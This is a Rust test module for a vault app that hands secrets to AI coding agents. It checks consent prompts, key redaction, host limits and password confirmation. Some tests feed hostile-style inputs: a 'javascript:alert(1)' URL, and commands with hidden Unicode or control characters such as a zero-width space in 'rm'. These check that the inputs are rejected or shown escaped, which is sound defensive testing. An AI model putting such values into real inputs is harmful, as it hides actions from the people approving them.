mod care;
mod doctor;
mod log_in;
mod organize;
mod phone;
mod plan;
mod projects;
mod review;
#[cfg(unix)]
mod share;
mod sign_in;
mod ways;
mod who;

use std::{
    io::{Read, Write},
    net::TcpListener,
    sync::{
        Arc,
        mpsc::{Receiver, channel},
    },
    thread,
};

use super::*;
use crate::{
    peer::Peer,
    proto::{Action, Call, Changes, HttpRequest, Op, Reply, Save, Step, WantedField},
    scan,
};

const MAIN: &str = "the main password";
const OTHER: &str = "another password";

struct App {
    hub: Arc<Hub>,
    events: Receiver<Event>,
    folder: tempfile::TempDir,
    vault: String,
}

/// An open app with one vault, “Main”.
fn app() -> App {
    let folder = tempfile::tempdir().unwrap();
    let (sender, events) = channel();
    let hub = Arc::new(Hub::new(&folder.path().join("home"), sender).unwrap());
    hub.create(MAIN).unwrap();
    let vault = hub.create_vault("Main", Icon::default(), MAIN, &folder.path().join("vaults"), true).unwrap();
    App { hub, events, folder, vault }
}

/// An agent whose signature is right.
fn signed(name: &str) -> Peer {
    Peer::fake(name, None, true)
}

impl App {
    fn add(&self, name: &str, edit: impl FnOnce(&mut Entry)) -> String {
        let mut entry = Entry::new(name);
        entry.set("KEY", &format!("secret-{name}"), FieldKind::Secret, 0);
        edit(&mut entry);
        self.hub.save_entry(&self.vault, entry).unwrap()
    }

    fn call(&self, op: Op, wait: u64) -> Reply {
        self.hub.handle(Call::new(op, wait), &signed("Codex"), &|| true)
    }

    fn run(&self, entry: &str, wait: u64) -> Reply {
        self.call(run_op(&[entry]), wait)
    }

    /// Makes a call on another thread and returns the request it leads to.
    fn call_and_ask(&self, op: Op) -> (thread::JoinHandle<Reply>, Request) {
        let hub = self.hub.clone();
        let call = thread::spawn(move || hub.handle(Call::new(op, 20), &signed("Codex"), &|| true));
        (call, self.asked())
    }

    fn asked(&self) -> Request {
        loop {
            if let Event::Asked(request) = self.events.recv_timeout(Duration::from_secs(5)).expect("nobody asked") {
                return *request;
            }
        }
    }

    fn entry(&self, name: &str) -> Entry {
        let id = self.hub.view().vaults.iter().flat_map(|v| &v.entries).find(|e| e.entry.name == name).expect("no such entry").entry.id.clone();
        self.hub.reveal(&self.vault, &id).unwrap()
    }

    fn notices(&self) -> Vec<String> {
        self.events.try_iter().filter_map(|e| if let Event::Notice(notice) = e { Some(notice.title) } else { None }).collect()
    }

    fn outcomes(&self) -> Vec<String> {
        self.hub.activity("", 100).unwrap().0.into_iter().map(|r| r.outcome).collect()
    }

    /// The person's own folder.
    fn user(&self) -> PathBuf {
        self.folder.path().join("home/user")
    }

    fn write(&self, path: &str, text: &str) -> PathBuf {
        let path = self.user().join(path);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(&path, text).unwrap();
        // The guard waits until whoever is writing has finished.
        let earlier = std::time::SystemTime::now() - Duration::from_secs(60);
        fs::File::options().write(true).open(&path).unwrap().set_modified(earlier).unwrap();
        path
    }
}

fn run_op(entries: &[&str]) -> Op {
    Op::Run {
        entries: entries.iter().map(|e| e.to_string()).collect(),
        references: vec![],
        command: vec!["deploy".into(), "it's".into()],
        directory: "/tmp".into(),
    }
}

fn answer(allow: bool, lasts: Lasts, whole_vault: bool) -> Answer {
    Answer { allow, lasts, whole_vault, message: String::new(), number: None }
}

fn value(reply: &Reply) -> Option<&str> {
    reply.values.as_ref().map(|v| v[0].value.as_str())
}

fn allow(capability: Capability, decision: Decision) -> impl FnOnce(&mut Entry) {
    move |entry| {
        entry.access.insert(capability, decision);
    }
}

#[test]
fn follows_the_entry() {
    let app = app();
    app.add("Open", allow(Capability::Run, Decision::Always));
    app.add("Closed", allow(Capability::Run, Decision::Never));
    app.add("Hidden", |e| {
        e.access = [Capability::Fetch, Capability::Send, Capability::Run, Capability::Code, Capability::Change].map(|c| (c, Decision::Never)).into()
    });
    app.add("Careful", |_| {});
    assert_eq!(value(&app.run("open", 0)), Some("secret-Open"));
    assert_eq!(value(&app.run("Main/Open", 0)), Some("secret-Open"));
    assert!(app.run("Closed", 0).error.unwrap().contains("can't be used in commands"));
    assert!(app.run("Hidden", 0).error.unwrap().contains("no entry named"));
    assert!(app.run("Nope/Open", 0).error.unwrap().contains("no vault named"));
    assert!(app.call(Op::Get { entry: "Careful".into(), field: "KEY".into() }, 0).error.unwrap().contains("can't be read"));
    let waiting = app.run("Careful", 0);
    assert!(waiting.pending.is_some() && waiting.values.is_none());

    let list = app.call(Op::List { search: String::new(), all: false }, 0);
    let names: Vec<_> = list.entries.as_ref().unwrap().iter().map(|e| e.name.as_str()).collect();
    assert_eq!(names, ["Careful", "Closed", "Open"]);
    assert!(!serde_json::to_string(&list).unwrap().contains("secret-"));
    let view = serde_json::to_string(&app.hub.view()).unwrap();
    assert!(!view.contains("secret-"), "windows don't get values either");

    app.hub.set_paused(true);
    assert!(app.run("Open", 0).error.unwrap().contains("paused"));
}

#[test]
fn asks_and_remembers_as_told() {
    let app = app();
    app.add("A", |_| {});
    app.add("B", |_| {});

    // Once: this request only, one time.
    let (call, request) = app.call_and_ask(run_op(&["A"]));
    let RequestKind::Access { action, capabilities, .. } = &request.kind else { panic!() };
    assert_eq!((action.as_str(), &capabilities[..]), (r"deploy 'it'\''s'", &[Capability::Run][..]));
    app.hub.answer(&request.id, answer(true, Lasts::Once, false)).unwrap();
    assert_eq!(value(&call.join().unwrap()), Some("secret-A"));
    assert!(app.run("A", 0).pending.is_some(), "it asks again");

    // The same request isn't asked twice, and an answer that comes late still counts.
    let id = app.asked().id;
    assert_eq!(app.run("A", 0).pending.as_deref(), Some(id.as_str()));
    app.hub.answer(&id, answer(true, Lasts::Once, false)).unwrap();
    assert!(app.call(Op::Wait { id }, 0).message.unwrap().contains("said yes"));
    assert_eq!(value(&app.run("A", 0)), Some("secret-A"));

    // An hour covers the entry, not the others.
    let id = app.run("A", 0).pending.unwrap();
    app.hub.answer(&id, answer(true, Lasts::Hour, false)).unwrap();
    for _ in 0..3 {
        assert_eq!(value(&app.run("A", 0)), Some("secret-A"));
    }
    let id = app.run("B", 0).pending.unwrap();

    // Always, for the whole vault, but only for this agent.
    app.hub.answer(&id, answer(true, Lasts::Always, true)).unwrap();
    assert_eq!(value(&app.run("B", 0)), Some("secret-B"));
    let other = app.hub.handle(Call::new(run_op(&["B"]), 0), &signed("Claude Code"), &|| true);
    assert!(other.pending.is_some());
    app.hub.lock();
    app.hub.unlock(MAIN).unwrap();
    assert_eq!(value(&app.run("B", 0)), Some("secret-B"), "it's saved in the vault");
}

#[test]
fn nothing_in_a_request_is_hidden() {
    let app = app();
    app.add("A", |_| {});
    let action = |command: &str| {
        let Op::Run { entries, references, directory, .. } = run_op(&["A"]) else { panic!() };
        let id = app.call(Op::Run { entries, references, directory, command: vec![command.into()] }, 0).pending.unwrap();
        let view = app.hub.view();
        let RequestKind::Access { action, .. } = &view.requests.iter().find(|r| r.id == id).unwrap().kind else { panic!() };
        action.clone()
    };
    // Its end would be read before the rest, a terminal would go back to the start of the line, and nobody would see a space.
    for (command, expected) in
        [("a\u{202e}b", r"'a\u{202e}b'"), ("a\rb", r"'a\u{d}b'"), ("rm\u{200b}x", r"'rm\u{200b}x'"), ("one\n\ttwo ñ 👩‍💻", "'one\n\ttwo ñ 👩‍💻'")]
    {
        assert_eq!(action(command), expected);
    }
}

#[test]
fn new_names_dont_cancel_what_waits() {
    let app = app();
    app.add("A", |_| {});
    let rename = |name: &str| app.hub.update_vault(&app.vault, name, Icon::default(), Access::default(), BTreeMap::new()).unwrap();
    let (call, request) = app.call_and_ask(run_op(&["Main/A"]));
    rename("Personal");
    app.hub.save_entry(&app.vault, Entry { name: "B".into(), ..app.entry("A") }).unwrap();
    app.hub.answer(&request.id, answer(true, Lasts::Once, false)).unwrap();
    assert_eq!(value(&call.join().unwrap()), Some("secret-A"));

    // The same for one that doesn't exist yet.
    let new = Changes { description: Some("New".into()), ..Default::default() };
    let (call, request) = app.call_and_ask(Op::Edit { entry: "Personal/C".into(), changes: Box::new(new) });
    rename("Work");
    app.hub.answer(&request.id, answer(true, Lasts::Once, false)).unwrap();
    assert!(call.join().unwrap().message.unwrap().contains("Changed “C”"));
    assert!(app.run("Personal/B", 0).pending.is_some(), "earlier names still work, because there may be links with them");
    assert!(app.run("Nope/B", 0).error.unwrap().contains("Vaults: Work."));
}

#[test]
fn refusing_stops_nagging() {
    let app = app();
    app.add("A", |_| {});
    let (call, request) = app.call_and_ask(run_op(&["A"]));
    let no = Answer { message: "Use the test key".into(), ..answer(false, Lasts::Once, false) };
    app.hub.answer(&request.id, no).unwrap();
    let error = call.join().unwrap().error.unwrap();
    assert!(error.contains("said no") && error.contains("Use the test key"));
    let again = app.run("A", 0);
    assert!(again.pending.is_none() && again.error.unwrap().contains("said no"));
    assert_eq!(app.outcomes(), ["Refused"]);
    assert!(app.hub.answer(&request.id, answer(true, Lasts::Always, true)).is_err(), "too late to change");
}

#[test]
fn a_command_with_several_entries_asks_for_each_once() {
    let app = app();
    app.add("A", |_| {});
    app.add("B", |e| e.fields[0].name = "OTHER".into());
    let op = run_op(&["A", "B"]);
    let first = app.call(op.clone(), 0).pending.unwrap();
    app.hub.answer(&first, answer(true, Lasts::Once, false)).unwrap();
    let second = app.call(op.clone(), 0).pending.unwrap();
    assert_ne!(first, second);
    app.hub.answer(&second, answer(true, Lasts::Once, false)).unwrap();
    assert_eq!(app.call(op.clone(), 0).values.unwrap().len(), 2);
    assert!(app.call(op, 0).pending.is_some());
    app.add("Same", allow(Capability::Run, Decision::Always));
    app.add("Same 2", allow(Capability::Run, Decision::Always));
    assert!(app.call(run_op(&["Same", "Same 2"]), 0).error.unwrap().contains("both named KEY"));
}

#[test]
fn links_in_env_files_get_one_value() {
    let app = app();
    app.add("A", |e| {
        e.set("SECOND", "two", FieldKind::Secret, 0);
        e.set("CODE", "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ", FieldKind::Otp, 0);
        e.access.insert(Capability::Run, Decision::Always);
    });
    let link = |field: &str| crate::proto::Reference { name: "MY_NAME".into(), entry: "A".into(), field: field.into() };
    let op = |field: &str| Op::Run { entries: vec![], references: vec![link(field)], command: vec!["x".into()], directory: String::new() };
    let reply = app.call(op("SECOND"), 0).values.unwrap();
    assert_eq!((reply.len(), reply[0].name.as_str(), reply[0].value.as_str()), (1, "MY_NAME", "two"));
    let code = app.call(op("CODE"), 0).values.unwrap();
    assert!(code[0].value.len() == 6, "a code, not the setup key");
    assert!(app.call(op("NOPE"), 0).error.unwrap().contains("no field named"));
}

#[test]
fn asks_to_unlock_and_goes_on() {
    let app = app();
    app.add("A", allow(Capability::Run, Decision::Always));
    let second = app.hub.create_vault("Second", Icon::default(), OTHER, &app.folder.path().join("elsewhere"), false).unwrap();
    let mut entry = Entry::new("In second");
    entry.set("KEY", "two", FieldKind::Secret, 0);
    entry.access.insert(Capability::Run, Decision::Always);
    app.hub.save_entry(&second, entry).unwrap();

    app.hub.lock();
    let (call, request) = app.call_and_ask(run_op(&["A"]));
    assert!(matches!(request.kind, RequestKind::Unlock { vault: None, .. }));
    assert!(app.hub.unlock("a wrong password").is_err());
    app.hub.unlock(MAIN).unwrap();
    assert_eq!(value(&call.join().unwrap()), Some("secret-A"));

    // The second vault isn't linked, so it stays locked until its own password is typed.
    assert!(app.run("In second", 0).error.unwrap().contains("locked vault (Second)"));
    assert_eq!(app.call(Op::List { search: String::new(), all: false }, 0).locked, ["Second"]);
    let (call, request) = app.call_and_ask(run_op(&["Second/In second"]));
    assert!(matches!(&request.kind, RequestKind::Unlock { vault: Some(id), .. } if *id == second));
    assert!(app.hub.unlock_vault(&second, MAIN, true).is_err());
    app.hub.unlock_vault(&second, OTHER, true).unwrap();
    assert_eq!(value(&call.join().unwrap()), Some("two"));

    app.hub.lock();
    app.hub.unlock(MAIN).unwrap();
    assert!(app.call(Op::List { search: String::new(), all: false }, 0).locked.is_empty(), "now one password opens both");
    app.hub.link_vault(&second, false).unwrap();
    app.hub.lock();
    app.hub.unlock(MAIN).unwrap();
    assert_eq!(app.call(Op::List { search: String::new(), all: false }, 0).locked, ["Second"]);
}

#[test]
fn a_person_fills_in_what_an_agent_needs() {
    let app = app();
    let wanted = |entry: &str| {
        Op::Request(CredentialRequest {
            entry: entry.into(),
            fields: vec![
                WantedField { name: "App ID".into(), kind: FieldKind::Text, hint: "In the dashboard".into() },
                WantedField { name: "SECRET".into(), ..Default::default() },
            ],
            hosts: vec!["https://graph.example.com/v1".into()],
            reason: "To publish".into(),
            url: "https://example.com/keys".into(),
            oauth: None,
        })
    };
    let (call, request) = app.call_and_ask(wanted("Meta"));
    let RequestKind::Credentials { request: form, vault, entry, .. } = &request.kind else { panic!() };
    assert_eq!((form.fields[0].name.as_str(), form.hosts[0].as_str()), ("APP_ID", "graph.example.com"));
    assert_eq!((vault.as_deref(), entry), (Some(app.vault.as_str()), &None));
    let mut filled = Entry { name: "Meta".into(), hosts: form.hosts.clone(), ..Default::default() };
    filled.set("APP_ID", "42", FieldKind::Text, 0);
    app.hub.fill(&request.id, &app.vault, filled, "It's the test app").unwrap();
    let message = call.join().unwrap().message.unwrap();
    assert!(message.contains("“Main/Meta”") && message.contains("left out: SECRET") && message.contains("test app"), "{message}");
    assert!(!message.contains("42"));

    // Later, for an entry that exists.
    let id = app.call(wanted("Meta"), 0).pending.unwrap();
    assert!(app.call(Op::Wait { id: id.clone() }, 0).pending.is_some());
    let mut entry = app.entry("Meta");
    entry.set("SECRET", "new", FieldKind::Secret, 0);
    app.hub.fill(&id, &app.vault, entry, "").unwrap();
    assert!(!app.call(Op::Wait { id }, 0).message.unwrap().contains("left out"));
    assert_eq!(app.entry("Meta").previous.len(), 1);

    let mut bad = CredentialRequest { entry: "X".into(), fields: vec![WantedField { name: "K".into(), ..Default::default() }], ..Default::default() };
    bad.url = "javascript:alert(1)".into();
    assert!(app.call(Op::Request(bad), 0).error.unwrap().contains("https://"));
}

#[test]
fn agents_can_save_values_without_seeing_them() {
    let app = app();
    let set = |entry: &str, value: Option<&str>| Op::Set {
        entry: entry.into(),
        field: "db password".into(),
        value: value.map(String::from),
        length: Some(40),
        kind: FieldKind::Secret,
        expires: 0,
        file: String::new(),
    };
    let id = app.call(set("Database", None), 0).pending.unwrap();
    app.hub.answer(&id, answer(true, Lasts::Once, false)).unwrap();
    let reply = app.call(set("Database", None), 0);
    assert_eq!(reply.message.as_deref(), Some("Saved DB_PASSWORD in “Database”."));
    let first = app.entry("Database").fields[0].value.clone();
    assert!(first.len() == 40 && !serde_json::to_string(&reply).unwrap().contains(&first));

    let id = app.call(set("Database", Some("mine")), 0).pending.unwrap();
    app.hub.answer(&id, answer(true, Lasts::Always, false)).unwrap();
    app.call(set("Database", Some("mine")), 0);
    app.call(set("Database", Some("mine too")), 0);
    let entry = app.entry("Database");
    assert_eq!(entry.fields[0].value, "mine too");
    assert_eq!(entry.previous.iter().map(|v| v.fields[0].value.as_str()).collect::<Vec<_>>(), ["mine", first.as_str()]);
}

/// Answers every request with what it received, or with a redirect or a token.
fn echo_server() -> u16 {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    thread::spawn(move || {
        let mut tokens = 0;
        for mut stream in listener.incoming().flatten() {
            let mut request = Vec::new();
            let mut byte = [0];
            while !request.ends_with(b"\r\n\r\n") && stream.read_exact(&mut byte).is_ok() {
                request.push(byte[0]);
            }
            let text = String::from_utf8_lossy(&request).into_owned();
            let length = text.lines().find_map(|l| l.to_lowercase().strip_prefix("content-length: ")?.parse().ok());
            let mut body = vec![0; length.unwrap_or(0)];
            let _ = stream.read_exact(&mut body);
            let text = text + &String::from_utf8_lossy(&body);
            let (head, body) = if text.contains("/redirect") {
                ("302 Found\r\nLocation: https://example.com/", String::new())
            } else if text.contains("/token") {
                tokens += 1;
                ("200 OK", format!(r#"{{"access_token":"fresh-token-{tokens}","expires_in":3600}}"#))
            } else if text.contains("/refuses") {
                ("401 Unauthorized", String::new())
            } else {
                ("200 OK", text)
            };
            let _ = write!(stream, "HTTP/1.1 {head}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}", body.len());
        }
    });
    port
}

fn http_op(method: &str, url: String, save: &[(&str, &str)]) -> Op {
    let headers = [("Authorization".to_string(), "Bearer {{KEY}}".to_string())].into();
    let save = save.iter().map(|(a, b)| (a.to_string(), b.to_string())).collect();
    Op::Http { entry: "Api".into(), request: HttpRequest { method: method.into(), url, headers, ..Default::default() }, save, stream: false }
}

#[test]
fn allows_exactly_this_and_nothing_else() {
    let app = app();
    let port = echo_server();
    let url = |path: &str| format!("http://localhost:{port}{path}");
    app.add("Api", |e| e.hosts = vec![format!("localhost:{port}")]);
    let same = |request: &Request| if let RequestKind::Access { same, .. } = &request.kind { same.clone() } else { None };
    let asks = |op: Op| {
        let reply = app.call(op, 0);
        assert!(reply.error.is_none(), "{:?}", reply.error);
        reply.pending.inspect(|id| app.hub.answer(id, answer(false, Lasts::Once, false)).unwrap()).is_some()
    };
    let ask = |op: Op| {
        app.events.try_iter().for_each(drop);
        app.call_and_ask(op)
    };
    let (call, request) = ask(http_op("GET", url("/me?page=1"), &[]));
    assert_eq!(same(&request), Some(format!("GET http://localhost:{port}/me")));
    app.hub.answer(&request.id, answer(true, Lasts::Same, true)).unwrap();
    assert!(call.join().unwrap().http.is_some());
    assert!(!asks(http_op("get", url("/me?page=2"), &[])), "what comes after the address can change");
    for (method, path) in [("GET", "/me/keys"), ("GET", "/"), ("POST", "/me"), ("DELETE", "/me")] {
        assert!(asks(http_op(method, url(path), &[])), "{method} {path}");
    }
    assert!(asks(http_op("GET", url("/me"), &[("NEW", "id")])), "saving part of it is something else");
    let other = app.hub.handle(Call::new(http_op("GET", url("/me"), &[]), 0), &signed("Claude Code"), &|| true);
    assert!(other.pending.is_some(), "it's only for that agent");

    // A command is the same in the same folder.
    let run = |command: &[&str], directory: &str| Op::Run {
        entries: vec!["Api".into()],
        references: vec![],
        command: command.iter().map(|part| part.to_string()).collect(),
        directory: directory.into(),
    };
    let (call, request) = ask(run(&["deploy", "to prod"], "/shop"));
    assert_eq!(same(&request).as_deref(), Some("deploy 'to prod'\nin /shop"));
    app.hub.answer(&request.id, answer(true, Lasts::Same, false)).unwrap();
    assert!(call.join().unwrap().values.is_some());
    assert!(!asks(run(&["deploy", "to prod"], "/shop")));
    for (command, directory) in [(&["deploy", "to prod"][..], "/other"), (&["deploy"], "/shop"), (&["deploy", "to", "prod"], "/shop")] {
        assert!(asks(run(command, directory)), "{command:?} in {directory}");
    }
    let list = app.call(Op::List { search: "Api".into(), all: false }, 0).entries.unwrap();
    assert_eq!(list[0].only.iter().map(|only| only.capability).collect::<Vec<_>>(), [Capability::Fetch, Capability::Run]);

    // Whatever's stricter still counts: a limit, a rule or a no.
    let entry = app.entry("Api");
    app.hub.save_entry(&app.vault, Entry { per_day: 1, ..entry.clone() }).unwrap();
    assert!(!asks(run(&["deploy", "to prod"], "/shop")), "that's the one it has today");
    assert!(asks(run(&["deploy", "to prod"], "/shop")));
    let rule = crate::model::Exception { methods: vec![], path: "/me".into(), decision: Decision::Ask };
    app.hub.save_entry(&app.vault, Entry { exceptions: vec![rule], ..entry.clone() }).unwrap();
    let (call, request) = ask(http_op("GET", url("/me?page=3"), &[]));
    assert_eq!(same(&request), None);
    app.hub.answer(&request.id, answer(true, Lasts::Same, false)).unwrap();
    assert!(call.join().unwrap().http.is_some(), "it's only that once");
    app.hub.save_entry(&app.vault, Entry { access: [(Capability::Run, Decision::Never)].into(), ..entry.clone() }).unwrap();
    assert!(app.call(run(&["deploy", "to prod"], "/shop"), 0).error.is_some());

    // There's nothing to say yes to for good if it's a new place, or something that's never the same.
    app.hub.save_entry(&app.vault, Entry { hosts: vec![], ..entry }).unwrap();
    for op in [
        http_op("GET", url("/me"), &[]),
        Op::Edit { entry: "Api".into(), changes: Box::new(Changes { description: Some("New".into()), ..Default::default() }) },
    ] {
        let id = app.call(op, 0).pending.unwrap();
        let request = app.hub.view().requests.into_iter().find(|r| r.id == id).unwrap();
        assert_eq!(same(&request), None);
        assert!(app.hub.answer(&id, answer(true, Lasts::Same, false)).is_err());
        app.hub.answer(&id, answer(false, Lasts::Once, false)).unwrap();
    }
}

#[test]
fn makes_requests_without_showing_the_key() {
    let app = app();
    let port = echo_server();
    let url = |path: &str| format!("http://localhost:{port}{path}");
    app.add("Api", |e| {
        e.hosts = vec![format!("localhost:{port}")];
        e.access = [(Capability::Fetch, Decision::Always), (Capability::Send, Decision::Ask), (Capability::Change, Decision::Always)].into();
    });
    let answer_to = |op: Op| app.call(op, 0).http.unwrap();
    let echoed = answer_to(http_op("GET", url("/a?k={{KEY}}"), &[]));
    let text = String::from_utf8(echoed.body).unwrap();
    assert!(text.contains("GET /a?k=[KEY hidden]") && text.to_lowercase().contains("authorization: bearer [key hidden]"), "{text}");
    assert_eq!(answer_to(http_op("GET", url("/redirect"), &[])).status, 302);
    assert!(app.call(http_op("POST", url("/a"), &[]), 0).pending.is_some(), "reading is allowed, changing asks");

    // Renewing a token: the new one is saved, and the agent doesn't see it.
    let reply = app.call(http_op("GET", url("/token"), &[("KEY", "access_token")]), 0);
    assert_eq!(reply.message.as_deref(), Some("Saved KEY."));
    let body = String::from_utf8(reply.http.unwrap().body).unwrap();
    assert!(body.contains("[KEY hidden]") && !body.contains("fresh-token-1"));
    assert_eq!(app.entry("Api").fields[0].value, "fresh-token-1");
    let reply = app.call(http_op("GET", url("/token"), &[("KEY", "nope")]), 0);
    assert!(reply.message.unwrap().contains("nothing was saved"));
    assert!(app.outcomes().iter().any(|o| o == "Allowed, answered 200"));
}

#[test]
fn a_new_host_always_asks() {
    let app = app();
    let port = echo_server();
    app.add("Api", allow(Capability::Fetch, Decision::Always));
    let op = |path: &str| http_op("GET", format!("http://localhost:{port}{path}"), &[]);
    let (call, request) = app.call_and_ask(op("/a"));
    assert!(matches!(&request.kind, RequestKind::Access { new_host: Some(host), .. } if *host == format!("localhost:{port}")));
    app.hub.answer(&request.id, answer(true, Lasts::Hour, false)).unwrap();
    assert_eq!(call.join().unwrap().http.unwrap().status, 200);
    let id = app.call(op("/b"), 0).pending.expect("an hour doesn't cover an unlisted host");
    app.hub.answer(&id, answer(true, Lasts::Always, false)).unwrap();
    assert!(app.call(op("/b"), 0).http.is_some() && app.call(op("/c"), 0).http.is_some());
    assert_eq!(app.entry("Api").hosts, [format!("localhost:{port}")]);
}

#[test]
fn changes_while_waiting_win() {
    let app = app();
    let id = app.add("A", |_| {});
    let (call, _) = app.call_and_ask(run_op(&["A"]));
    let mut entry = app.entry("A");
    entry.access.insert(Capability::Run, Decision::Never);
    app.hub.save_entry(&app.vault, entry).unwrap();
    assert!(call.join().unwrap().error.unwrap().contains("can't be used"));

    app.add("B", |_| {});
    let (call, _) = app.call_and_ask(run_op(&["B"]));
    app.hub.lock();
    assert!(call.join().unwrap().error.is_some());
    app.hub.unlock(MAIN).unwrap();
    app.hub.delete_entry(&app.vault, &id).unwrap();
    assert!(app.run("A", 0).error.is_some());

    let gone = app.hub.handle(Call::new(run_op(&["B"]), 20), &signed("Codex"), &|| false);
    assert!(gone.values.is_none());
}

#[test]
fn confirming_protects_what_matters() {
    let app = app();
    let (id, hub, vault) = (app.add("A", |_| {}), &app.hub, app.vault.as_str());
    hub.set_settings(Settings { confirm: true, ..Default::default() }).unwrap();
    let request = app.run("A", 0).pending.unwrap();
    let yes = |id: &str| hub.answer(id, answer(true, Lasts::Once, false));
    let program = std::env::current_exe().unwrap().to_string_lossy().into_owned();
    let see: Access = [(Capability::See, Decision::Always)].into();
    let step = |action, to: &str| [Step { action, entry: id.clone(), to: to.into() }];
    for (what, result) in [
        ("a yes", yes(&request)),
        ("seeing a value", hub.reveal(vault, &id).map(drop)),
        ("saving", hub.save_entry(vault, Entry::new("B")).map(drop)),
        ("a new key", hub.change_key(vault, &id, &[Field::new("KEY", "new", FieldKind::Secret)], true).map(drop)),
        ("a new name", hub.organize(&step(Action::Rename, "B"))),
        ("less care", hub.set_careful(vault, &id, false)),
        ("signing in", hub.start_sign_in(vault, &id, None).map(drop)),
        ("the settings", hub.set_settings(Settings::default())),
        ("what a vault allows", hub.update_vault(vault, "Main", Icon::default(), see, Default::default())),
        ("another password", hub.change_vault_password(vault, OTHER)),
        ("a link", hub.link_vault(vault, false)),
        ("the end of a vault", hub.delete_vault(vault).map(drop)),
        ("the key to all of them", hub.key_to_remember().map(drop)),
        ("a new sheet", hub.make_sheet().map(drop)),
        ("the sheet", hub.sheet().map(drop)),
        ("the end of the sheet", hub.cancel_sheet()),
        ("always", hub.always_allow("Codex", vault, &id)),
        ("another agent", hub.add_agent("Hermes", &program)),
        ("one that was stopped", hub.resume("Codex")),
        ("a night", hub.start_night(now() + HOUR, NightChoice::default())),
        ("a phone", hub.start_phone("no token").map(drop)),
        ("the values in a file", hub.undo_clean(Path::new("/nowhere"))),
        ("the activity", hub.clear_activity()),
    ] {
        assert_eq!(result, Err(Error("confirm".into())), "{what}");
    }

    // So does a yes to anything else an agent can ask for.
    let ask = |kind: RequestKind| {
        let who = Agent { name: "Codex".into(), trust: Trust::Verified, file: String::new(), program: None };
        let Ok(id) = hub.ask(&mut hub.lock_state(), &who, kind, new_id()) else { panic!("it can't ask") };
        id
    };
    let (vault, vault_name, entry, icon) = (app.vault.clone(), "Main".to_string(), id.clone(), Icon::default());
    let key = PossibleKey {
        vault: vault.clone(),
        vault_name: vault_name.clone(),
        entry: entry.clone(),
        name: "A".into(),
        icon: icon.clone(),
        account: String::new(),
    };
    let need = Needed { vault, vault_name, entry, entry_name: "A".into(), icon, capabilities: vec![Capability::Run], careful: vec![], outside: false };
    let chosen = [(id.clone(), vec![Capability::Run])].into();
    let plan = ask(RequestKind::Plan { reason: "Report".into(), needs: vec![need], minutes: 60, uses: 10, free: vec![] });
    let code = ask(RequestKind::Key { code: "a/b/c".into(), owner: "a/b".into(), action: "Pull".into(), directory: None, keys: vec![key], purpose: None });
    let form = ask(RequestKind::Credentials { request: CredentialRequest::default(), vault: None, entry: None, sign_in: None });
    let number = ask(RequestKind::Number { numbers: [1, 2, 3], right: 2, program: None });
    for (what, result) in [
        ("a plan", hub.allow_plan(&plan, &chosen, 60, 10, "")),
        ("a key for some code", hub.choose_key(&code, &id, false)),
        ("a form", hub.fill(&form, &app.vault, Entry::new("New"), "")),
        ("a number", hub.answer(&number, Answer { number: Some(2), ..answer(true, Lasts::Once, false) })),
        ("the brake", yes(&ask(RequestKind::Brake { reason: "It's in a loop.".into() }))),
        ("other names", yes(&ask(RequestKind::Organize { steps: vec![] }))),
        ("a server", yes(&ask(RequestKind::Share { host: "server".into(), address: None }))),
    ] {
        assert_eq!(result, Err(Error("confirm".into())), "{what}");
    }

    // A no doesn't, and neither does what makes less possible.
    for id in [plan, code, form, number] {
        hub.answer(&id, answer(false, Lasts::Once, false)).unwrap();
    }
    hub.set_paused(true);
    hub.set_paused(false);
    assert!(hub.confirm_with_password("not the password").is_err());
    hub.confirm_with_password(MAIN).unwrap();
    yes(&request).unwrap();
    assert_eq!(value(&app.run("A", 0)), Some("secret-A"));
}

#[test]
fn a_new_computer_finds_vaults_in_a_folder() {
    let app = app();
    app.add("A", allow(Capability::Run, Decision::Always));
    let shared = app.folder.path().join("vaults");
    let (sender, _events) = channel();
    let other = Hub::new(&app.folder.path().join("other home"), sender).unwrap();
    other.create(OTHER).unwrap();
    other.add_folder(&shared).unwrap();
    let view = other.view();
    assert_eq!((view.vaults.len(), view.vaults[0].name.as_str(), view.vaults[0].is_open), (1, "Main", false));
    other.unlock_vault(&app.vault, MAIN, true).unwrap();
    app.add("B", |_| {});
    other.refresh();
    assert_eq!(other.view().vaults[0].entries.len(), 2);
    other.lock();
    other.unlock(OTHER).unwrap();
    assert!(other.view().vaults[0].is_open);
    other.change_main_password(OTHER, "yet another password").unwrap();
    other.lock();
    assert!(other.unlock(OTHER).is_err());
    other.unlock("yet another password").unwrap();
    other.remove_folder(&shared).unwrap();
    assert!(other.view().vaults.is_empty());
    assert_eq!(find_files(&[shared]).len(), 1, "the file stays");
}

#[test]
fn requests_expire() {
    let app = app();
    app.add("A", |_| {});
    let id = app.run("A", 0).pending.unwrap();
    app.hub.lock_state().requests[0].expires = 0;
    app.hub.refresh();
    assert!(app.hub.answer(&id, answer(true, Lasts::Once, false)).is_err());
    assert_eq!(app.outcomes(), ["No answer"]);
}

#[test]
fn settings_can_loosen_or_tighten_everything_at_once() {
    let app = app();
    let port = echo_server();
    app.add("Api", |_| {});
    app.add("Strict", allow(Capability::Run, Decision::Ask));
    let everything = |decision| Rules { access: Capability::ALL.map(|c| (c, decision)).into(), agents: BTreeMap::new() };
    let set = |rules: Rules| app.hub.set_settings(Settings { rules, ..app.hub.settings() }).unwrap();

    set(everything(Decision::Always));
    assert_eq!(value(&app.run("Api", 0)), Some("secret-Api"));
    assert_eq!(value(&app.call(Op::Get { entry: "Api".into(), field: "KEY".into() }, 0)), Some("secret-Api"));
    assert_eq!(app.call(http_op("GET", format!("http://localhost:{port}/a"), &[]), 0).http.unwrap().status, 200, "hosts don't matter now");
    assert!(app.run("Strict", 0).pending.is_some(), "one entry can still be careful");

    set(Rules { agents: [("Codex".into(), Access::from([(Capability::Run, Decision::Never)]))].into(), ..everything(Decision::Always) });
    assert!(app.run("Api", 0).error.is_some(), "one agent can be kept out");

    set(Rules { access: [(Capability::Fetch, Decision::Always), (Capability::Elsewhere, Decision::Never)].into(), agents: BTreeMap::new() });
    let refused = app.call(http_op("GET", format!("http://localhost:{port}/a"), &[]), 0);
    assert!(refused.pending.is_none() && refused.error.unwrap().contains("can't be sent to localhost"));
}

#[test]
fn gives_out_one_time_codes_but_never_their_setup() {
    let app = app();
